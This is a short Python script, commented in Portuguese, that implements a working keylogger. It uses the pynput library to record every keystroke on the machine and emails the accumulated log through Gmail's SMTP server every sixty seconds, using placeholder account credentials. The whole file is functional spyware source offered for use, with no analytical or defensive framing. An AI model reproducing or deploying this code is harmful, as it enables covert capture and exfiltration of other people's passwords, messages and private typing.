import pynput.keyboard
import smtplib
import threading

# Configurações de E-mail
EMAIL_ADDRESS = "seu_email@gmail.com"
EMAIL_PASSWORD = "sua_senha_de_app" # Use Senhas de App do Google, não a senha real
SEND_INTERVAL = 60 # Enviar log a cada 60 segundos

class Keylogger:
    def __init__(self, interval, email, password):
        self.log = "Keylogger Started..."
        self.interval = interval
        self.email = email
        self.password = password

    def append_to_log(self, string):
        self.log = self.log + string

    def process_key_press(self, key):
        try:
            current_key = str(key.char)
        except AttributeError:
            if key == key.space:
                current_key = " "
            elif key == key.enter:
                current_key = " [ENTER]\n"
            elif key == key.backspace:
                current_key = " [BACKSPACE]"
            else:
                current_key = " [" + str(key) + "]"
        self.append_to_log(current_key)

    def send_mail(self, email, password, message):
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(email, password)
            server.sendmail(email, email, message)
            server.quit()
        except Exception as e:
            print(f"Erro ao enviar e-mail: {e}")

    def report(self):
        self.send_mail(self.email, self.password, "\n".join([self.log]))
        self.log = "" # Limpa o log após enviar
        timer = threading.Timer(self.interval, self.report)
        timer.start()

    def start(self):
        keyboard_listener = pynput.keyboard.Listener(on_press=self.process_key_press)
        with keyboard_listener:
            self.report()
            keyboard_listener.join()

# Execução
my_keylogger = Keylogger(SEND_INTERVAL, EMAIL_ADDRESS, EMAIL_PASSWORD)
my_keylogger.start()
